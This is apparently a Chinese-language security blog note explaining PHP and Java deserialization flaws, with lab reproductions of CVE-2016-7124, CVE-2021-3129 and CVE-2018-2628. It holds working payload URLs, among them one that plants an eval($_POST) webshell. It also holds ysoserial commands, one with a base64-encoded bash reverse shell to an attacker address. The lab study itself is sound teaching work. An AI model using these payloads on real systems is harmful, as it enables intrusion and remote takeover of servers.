---
id: 1313
title: 反序列化
date: 2026-01-12
tags: [漏洞原理, 反序列化, 2026]
status: published
author: K4
cover: null
---

（反）序列化给我们传递对象提供了一种简单的方法。serialize()将一个对象转换成一个字符串，
unserialize()将字符串还原为一个对象，在PHP应用中，序列化和反序列化一般用做缓存，比如session
缓存，cookie等。
常见的PHP魔术方法：

```
__construct： 在创建对象时候初始化对象，一般用于对变量赋初值。
__destruct： 和构造函数相反，当对象所在函数调用完毕后执行。
__toString：当对象被当做一个字符串使用时调用。
__sleep:序列化对象之前就调用此方法(其返回需要一个数组)
__wakeup:反序列化恢复对象之前调用该方法
__call:当调用对象中不存在的方法会自动调用该方法。
__get:在调用私有属性的时候会自动执行
__isset()在不可访问的属性上调用isset()或empty()触发
__unset()在不可访问的属性上使用unset()时触发
```


> ![PHP 序列化结果在线验证](assets/images/deserialization.png)
>
> *图：PHP 序列化结果在线验证*

## 语法一

```
string serialize ( mixed $value )
```

## 实例一

序列化

```
<?php
$a = array('a' => 'Apple' ,'b' => 'banana' , 'c' => 'Coconut');
//序列化数组
$s = serialize($a);
echo $s;
//输出结果：a:3:{s:1:"a";s:5:"Apple";s:1:"b";s:6:"banana";s:1:"c";s:7:"Coconut";}
?>
```

输出结果（通过链接进行PHP测试：https://c.runoob.com/compile/1）


unserialize() 函数用于将通过 serialize() 函数序列化后的对象或数组进行反序列化，并返回原始的对象结构。

## 语法二

```
mixed unserialize ( string $str )
```

## 实例二

反序列化还原

```
<?php
$str = 'a:3:{s:1:"a";s:5:"Apple";s:1:"b";s:6:"banana";s:1:"c";s:7:"Coconut";}';
$unserialized_data = unserialize($str);
print_r($unserialized_data);
?>
```


php允许保存一个对象方便以后重用，这个过程被称为序列化。在传递变量的过程中，有可能遇到变量值要跨脚本文件传递的过程。试想，如果在一个脚本中想要调用之前一个脚本的变量，但是前一个脚本已经执行完毕，所有的变量和内容释放掉了，我们要如何操作呢?
难道要前一个脚本不断的循环，等待后面脚本调用?这肯定是不现实的。serialize和unserialize就是用来解决这一问题的。serialize可以将变量转换为字符串并且在转换中可以保存当前变量的值；unserialize则可以将serialize生成的字符串变换回变量。

## PHP反序列化漏洞成因

PHP类中有一种特殊函数体的存在叫魔法函数，magic函数命名是以符号开头的，比如construct,destruct, toString, sleep, wakeup等等。这些函数在某些情况下会自动调用。而在反序列化时，如果反序列化对象中存在魔法函数，使用unserialize()函数同时也会触发。这样，一旦我们能够控制unserialize()入口，那么就可能引发对象注入漏洞。

如以下代码

vi test.php

```
<?php
class Test{
var $test = "123";
function __wakeup(){$fp = fopen("farmsec.php", 'w');
fwrite($fp, $this -> test);
fclose($fp);
}
}
$test1 = $_GET['test'];
print_r($test1);
echo "<br />";
$seri = unserialize($test1);
require "farmsec.php";
?>
```

构造payload：

```
http://ip/test.php?test=O:4:"Test":1:{s:4:"test";s:18:"<?php%20phpinfo();?>";}
```


# CVE-2016-7124php反序列化漏洞复现

PHP（PHP：HypertextPreprocessor，PHP：超文本预处理器）是PHPGroup和开放源代码社区共同维
护的一种开源的通用计算机脚本语言。该语言主要用于Web开发，支持多种数据库及操作系统。
PHP5.6.25之前版本和7.0.10之前的7.x版本中的ext/standard/var_unserializer.c文件存在安全漏洞，该
漏洞源于程序没有正确处理无效的对象。远程攻击者可借助特制的序列化数据利用该漏洞造成拒绝服
务。

## 0X00漏洞原因

如果存在 _wakeup 方法，调用 _unserilize() 方法前则先调用 _wakeup 方法，但是序列化字符串中
表示对象属性个数的值大于真实的属性个数时会跳过 __wakeup 的执行

## 0X01漏洞影响版本

```
PHP5 < 5.6.25
PHP7 < 7.0.10
```



## 0X03漏洞环境搭建



## 0X04漏洞复现

测试脚本如下：

vi test.php

```
<?php
class test{
public $name = "faairy";
public function
__wakeup(){
echo "this is __wakeup<br>";
}
public function __destruct(){
echo "this is __destruct<br>";
}
}
$str = $_GET["s"];
@$un_str = unserialize($str);
echo
$un_str->name."<br>";
?>
```

脚本上标明接收s参数，对其反序列化后输出name属性的值。
编写poc访问该脚本:
Poc为:

```
http://ip/test.php?s=O:4:"test":1:{s:4:"name";s:5:"fairy";}
```

访问结果如下图所示:


根据访问结果可以看到反序列化之前先调用了_wakeup（"test":1 就是调用wakeup对象） 方法，再调
用 destruct 方法。
将传入的序列化数据的对象变量个数由1更改为2，页面只执行了__destruct方法，而且没有输出name，
是由于反序列化数据时失败无法创建对象。

```
http://10.1.11.138/test.php?s=O:4:%22test%22:2:{s:4:%22name%22;s:5:%22fairy%22;}
```


修改测试脚本如下：

vi poc7124.php

```
<?php
class test{
public $name = "fairy";
public function
__wakeup(){
echo "this is __wakeup<br>";
foreach(get_object_vars($this) as $k => $v){
$this->$k = null;
}
}
public function __destruct(){
echo "this is __destruct<br>";
$fp = fopen("/var/www/html/poc.php","w");
fputs($fp,$this->name);
fclose($fp);
}
}
$str = $_GET["s"];
@$un_str = unserialize($str);
echo
$un_str->name."<br>";?>
```

构造Poc进行写入一句话木马操作。
Poc为：

```
http://ip/poc7124.php?s=O:4:"test":1:{s:4:"name";s:29:"<?php@eval($_POST['123']);?>";}
```


在对应的文件夹找到刚刚写入的文件poc.php，发现文件中内容为空，没有一句话木马，说明写入失
败。


失败原因为：destruct方法在调用时将name参数写入poc.php文件但是由于wakeup方法清除了对象属
性，所以在调用__destruct
时已经没有了name属性，因此文件将会写入失败。
将Poc中对象属性个数改为2继续尝试
Poc为：

```
http://ip/poc7124.php?s=O:4:"test":2:{s:4:"name";s:29:"<?php @eval($_POST['123']);?>";}
```

执行后效果展示


进入后台查看


使用webshell工具进行连接


# CVE-2021-3129-LaravelDebug mode 远程代码执行漏洞

## 0x00 漏洞简介

Laravel开启了Debug模式时，由于Laravel自带的Ignition 组件对file_get_contents()和
file_put_contents()函数的不安全使用，攻击者可以通过发起恶意请求，构造恶意Log文件等方式触发
Phar反序列化，最终造成远程代码执行。

## 0x01 影响版本及条件

需要laravel开启Debug模式（config->app.php中打开laravel的debug mode）最终造成远程代码执
行。

```
Laravel <= 8.4.2
Ignition <2.5.2
```

## 0x02 漏洞搭建

上传漏洞环境至靶场


进入目录docker启动


## 0X03 漏洞复现

1.访问http://10.1.11.138:8888/点击Generate app key生成key


2.点击Refresh now刷新页面即可完成环境初始化


3.laravel主页面


4.执行脚本

```
python3 exp.py http://172.16.60.1:8888
```


就可以远程执行命令了，此处的命令可以使用文本编辑器查找替换功能将 'cat /etc/passwd' 任意修
改为我们想执行的命令


vi exp.py


反弹shell




# JAVA反序列化

序列化是让Java对象脱离Java运行环境的一种手段，可以有效的实现多平台之间的通信、对象持久化存储。

Java 序列化是指把 Java 对象转换为字节序列的过程便于保存在内存、文件、数据库中，ObjectOutputStream类的 writeObject() 方法可以实现序列化。

反序列化是指把字节序列恢复为 Java 对象的过程，ObjectInputStream 类的 readObject() 方法用于反序列化。

漏洞成因序列化和反序列化本身并不存在问题。但当输入的反序列化的数据可被用户控制，那么攻击者即可通过构造恶意输入，让反序列化产生非预期的对象，在此过程中执行构造的任意代码

相关知识链接

```
https://www.cnblogs.com/Fluorescence-tjy/p/11222052.html
https://www.freebuf.com/vuls/229140.html
```

# CVE-2018-2628 weblogic 反序列化

## 0X00漏洞简介

JRMP:java remote method protocol，Java远程方法协议JRMP是的Java技术协议的具体对象为希望和远程引用。JRMP只能一个Java特有的,基于流的协议。相对于的RMI - IIOP的 ，该协议JRMP只能是一个对象的Java到Java的远程调用，这使得它依赖语言，意思是客户端和服务器必须使用Java。JRMP:Java远程消息交换协议JRMP（Java Remote MessagingProtocol）该协议基于TCP/IP，既然是作为信息交换协议，必然存在接收和发送两个端点，JRMPListener可以粗糙的理解为发送端，在本实验中意为攻击机上1099端口与weblogic靶机上的7001进行通信达到远程命令执行的目的。


## 0X01漏洞影响版本

```
10.3.6.0
12.1.3.0
12.2.1.2
12.2.1.3
```

## 0X02漏洞搭建

上传靶场环境内容



启动weblogic反序列化漏洞CVE-2018-2628环境

```
cd java/
cd java/CVE-2018-2628/
ls
docker-compose up -d
```


## 0X02漏洞复现

靶机地址 http://10.1.11.138:7001/console/login/LoginForm.jsp


攻击机为kali linux
在JRMPListener主机上运行命令

```
##在tmp目录下新建sss666.txt
/usr/lib/jvm/jdk1.8.0_281/bin/java -cp ysoserial-all.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections1 'touch /tmp/sss666.txt'

##获取shell
/usr/lib/jvm/jdk1.8.0_281/bin/java -cp ysoserial-all.jar ysoserial.exploit.JRMPListener 6666 Jdk7u21 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xNzIuMTYuMTAuMTUvMjMzMyAwPiYx}|{base64,-d}|{bash,-i}'

```


运行exploit脚本

```
python2 cve-2018-2628-exploit.py 10.1.11.138 7001 ysoserial-all.jar 172.16.10.15 1099 JRMPClient
##前一个ip地址为靶场地址 后一个iP地址为攻击机地址
运行脚本报错发现是因为脚本里面调用的java和启动ysoserial-all.jar脚本不一致
方式一 让系统保持jdk1.8或者11不能太高
方式二 更改脚本里面的代码让其脚本指定java版本
```

运行脚本报错


更改代码，让其脚本指定运行系统的较低的java环境


更改代码后成功运行脚本


查看JRMPListener主机,weblogic主机正在读取


进入docker靶机查看文件是否创建成功

```
docker ps -a
docker exec -ti 2d bash
cd /tmp
ls
```


获取shell

开启监听

```
/usr/lib/jvm/jdk1.8.0_281/bin/java -cp ysoserial-all.jar ysoserial.exploit.JRMPListener 6666 Jdk7u21 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xNzIuMTYuMTAuMTUvMjMzMyAwPiYx}|{base64,-d}|{bash,-i}'
```


执行攻击


监听成功


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
